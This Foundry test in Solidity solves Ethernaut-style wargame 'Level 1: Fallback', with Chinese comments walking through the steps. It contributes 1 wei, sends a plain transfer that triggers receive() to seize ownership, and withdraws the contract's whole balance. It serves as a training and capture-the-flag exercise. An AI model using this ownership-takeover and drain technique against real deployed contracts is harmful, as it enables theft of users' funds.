// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {FallbackFactory} from "../src/levels/FallbackFactory.sol";
import {Fallback} from "../src/levels/Fallback.sol";

// Level 1: Fallback
// 攻击链：contribute 1 wei 拿到贡献值 → 直接转账触发 receive → 夺取 owner
contract Level01_Fallback_Test is Test {
    address public player = makeAddr("player");
    FallbackFactory public factory;
    Fallback public instance;

    function setUp() public {
        factory = new FallbackFactory();
        instance = Fallback(payable(factory.createInstance(player)));
        vm.deal(player, 1 ether);
    }

    function test_Solve() public {
        // 开局：owner 是工厂，不是我们
        assertTrue(instance.owner() != player);

        // ① 捐 1 wei：满足 receive 的 contributions > 0 条件
        vm.prank(player);
        instance.contribute{value: 1 wei}();
        assertGt(instance.contributions(player), 0); // player 的贡献值 > 0

        // ② 直接转账 1 wei（空 calldata）触发 receive → owner = player
        vm.prank(player);
        (bool ok, ) = payable(address(instance)).call{value: 1 wei}("");
        assertTrue(ok);

        // ③ owner 已被夺下
        assertEq(instance.owner(), player, "ownership not taken");

        // ④ 以 owner 身份提光余额（含我们刚捐的 2 wei）
        vm.prank(player);
        instance.withdraw();
        assertEq(address(instance).balance, 0, "balance not drained");

        // 通关：工厂验证 owner == player 且余额为 0
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 1 not cleared"
        );
    }
}
